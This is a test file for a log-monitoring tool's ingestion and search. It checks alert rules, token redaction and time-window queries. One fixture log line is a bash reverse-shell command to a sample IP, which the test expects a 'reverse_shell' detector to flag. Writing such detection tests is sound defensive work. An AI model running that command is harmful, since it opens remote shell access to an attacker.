import { beforeEach, describe, expect, it, vi } from "vitest";

// These tests stub global fetch with fake hosts; SSRF blocking is covered in http-guard/ and channels.ssrf.test.ts.
vi.mock("@/lib/http-guard/safe-fetch", async (orig) => ({
  ...(await orig<typeof import("@/lib/http-guard/safe-fetch")>()),
  guardedFetch: (input: RequestInfo | URL, init?: RequestInit) => globalThis.fetch(input, init),
}));
import { resetAlertCooldowns } from "@/lib/alerts/cooldown";
import { setAlertsPaused } from "@/lib/alerts/pause";
import { getDb, resetDbForTests } from "@/lib/db/client";
import {
  createOrgAndAdmin,
  registerAgentPersistent,
  upsertAlertChannel,
} from "@/lib/db/store";
import { ingestAgentLogs, searchLogEvents } from "./ingest";
import { parseLogRange } from "./range";

describe("log ingest + search", () => {
  beforeEach(() => {
    process.env.HEIMDALL_DB_DRIVER = "pglite";
    process.env.HEIMDALL_BOOTSTRAP_TOKEN = "test-token";
    delete process.env.DATABASE_URL;
    resetDbForTests();
    resetAlertCooldowns();
    setAlertsPaused(false);
  });

  it("stores lines, matches rules, and fires alerts", async () => {
    const { org } = await createOrgAndAdmin({
      orgName: "Log Org",
      adminName: "Admin",
      email: "logs@example.com",
      password: "CorrectHorse1",
    });

    const fetchMock = vi.fn(async () => new Response("ok", { status: 200 }));
    vi.stubGlobal("fetch", fetchMock);

    await upsertAlertChannel({
      orgId: org.id,
      kind: "slack",
      config: { url: "https://hooks.example/slack" },
    });

    const registered = await registerAgentPersistent({
      token: "test-token",
      hostname: "edge-logs",
      version: "0.7.0",
    });
    expect(registered.ok).toBe(true);
    if (!registered.ok) return;

    const result = await ingestAgentLogs({
      agentId: registered.agent.id,
      lines: [
        {
          source: "/var/log/auth.log",
          line: "Failed password for root from 203.0.113.50 port 43321 ssh2",
        },
        {
          source: "/var/log/auth.log",
          line: "Accepted publickey for deploy from 10.0.0.8 port 52222 ssh2",
        },
        {
          source: "stdout",
          line: "bash -i >& /dev/tcp/203.0.113.9/4444 0>&1",
        },
      ],
    });

    expect(result.ok).toBe(true);
    if (!result.ok) return;
    expect(result.accepted).toBe(3);
    expect(result.matches).toBeGreaterThanOrEqual(2);
    expect(result.alertsFired).toBeGreaterThanOrEqual(1);
    expect(fetchMock).toHaveBeenCalled();

    const matches = await searchLogEvents({
      orgId: org.id,
      matchesOnly: true,
    });
    expect(matches.length).toBeGreaterThanOrEqual(2);
    expect(matches.some((m) => m.matches.some((x) => x.ruleId === "reverse_shell"))).toBe(
      true,
    );

    const ssh = await searchLogEvents({
      orgId: org.id,
      ruleId: "ssh_failed_password",
    });
    expect(ssh.length).toBeGreaterThanOrEqual(1);

    vi.unstubAllGlobals();
  });

  it("redacts Heimdall tokens and records routine sudo without alerting", async () => {
    const { org } = await createOrgAndAdmin({
      orgName: "Sudo Org",
      adminName: "Admin",
      email: "sudo@example.com",
      password: "CorrectHorse1",
    });
    const registered = await registerAgentPersistent({
      token: "test-token",
      hostname: "media",
      version: "0.7.0",
    });
    expect(registered.ok).toBe(true);
    if (!registered.ok) return;

    const token = "hdt_FAKEtoken1111111111111111111111111111";
    const result = await ingestAgentLogs({
      agentId: registered.agent.id,
      lines: [
        {
          source: "journald",
          line: `{"_CMDLINE":"sudo TOKEN=${token} bash","MESSAGE":"dan : TTY=/dev/pts/0 ; PWD=/home/dan ; USER=root ; COMMAND=/usr/bin/bash","SYSLOG_IDENTIFIER":"sudo"} sudo: dan : TTY=/dev/pts/0 ; PWD=/home/dan ; USER=root ; COMMAND=/usr/bin/bash`,
        },
      ],
    });
    expect(result.ok).toBe(true);
    if (!result.ok) return;
    expect(result.matches).toBe(1);
    expect(result.alertsFired).toBe(0);

    const db = await getDb();
    const stored = await db.query<{ line: string; severity: string }>(
      `SELECT line, severity FROM log_events WHERE org_id = $1`,
      [org.id],
    );
    expect(stored.rows).toHaveLength(1);
    expect(stored.rows[0].line).not.toContain(token);
    expect(stored.rows[0].line).toContain("TOKEN=hdt_[REDACTED]");
    expect(stored.rows[0].severity).toBe("low");

    const rules = await db.query<{ metric: string }>(
      `SELECT metric FROM alert_rules WHERE org_id = $1 AND metric LIKE 'log_match:sudo%'`,
      [org.id],
    );
    expect(rules.rows.map((r) => r.metric)).toEqual(["log_match:sudo_abuse"]);
  });

  describe("search time window", () => {
    async function seed() {
      const { org } = await createOrgAndAdmin({
        orgName: "Window Org",
        adminName: "Admin",
        email: "window@example.com",
        password: "CorrectHorse1",
      });
      const db = await getDb();
      const day = 86_400_000;
      for (const [id, daysAgo] of [
        ["log_recent", 1],
        ["log_old", 10],
      ] as const) {
        await db.query(
          `INSERT INTO log_events (id, org_id, source, line, observed_at, matched_rules_json)
           VALUES ($1,$2,'t','line '||$1,$3,'[{"ruleId":"x"}]')`,
          [id, org.id, new Date(Date.now() - daysAgo * day).toISOString()],
        );
      }
      return org;
    }

    it("defaults to the last 7 days", async () => {
      const org = await seed();
      const rows = await searchLogEvents({ orgId: org.id, matchesOnly: true });
      expect(rows.map((r) => r.id)).toEqual(["log_recent"]);
    });

    it("an explicit since overrides the default", async () => {
      const org = await seed();
      const rows = await searchLogEvents({
        orgId: org.id,
        since: new Date(Date.now() - 30 * 86_400_000),
      });
      expect(rows.map((r) => r.id).sort()).toEqual(["log_old", "log_recent"]);
    });

    it("since null (all time) has no lower bound", async () => {
      const org = await seed();
      const rows = await searchLogEvents({ orgId: org.id, since: null, limit: 1 });
      expect(rows).toHaveLength(1);
      const all = await searchLogEvents({ orgId: org.id, since: null });
      expect(all).toHaveLength(2);
    });

    it("parses the range param", () => {
      const now = Date.parse("2026-01-10T00:00:00Z");
      expect(parseLogRange(undefined, now)).toEqual({ range: "7d", since: new Date("2026-01-03T00:00:00Z") });
      expect(parseLogRange("7d", now).range).toBe("7d");
      expect(parseLogRange("all", now)).toEqual({ range: "all", since: null });
      expect(parseLogRange("junk", now).range).toBe("7d");
      expect(parseLogRange("2026-01-05", now)).toEqual({ range: "since", since: new Date("2026-01-05T00:00:00Z") });
    });
  });
});
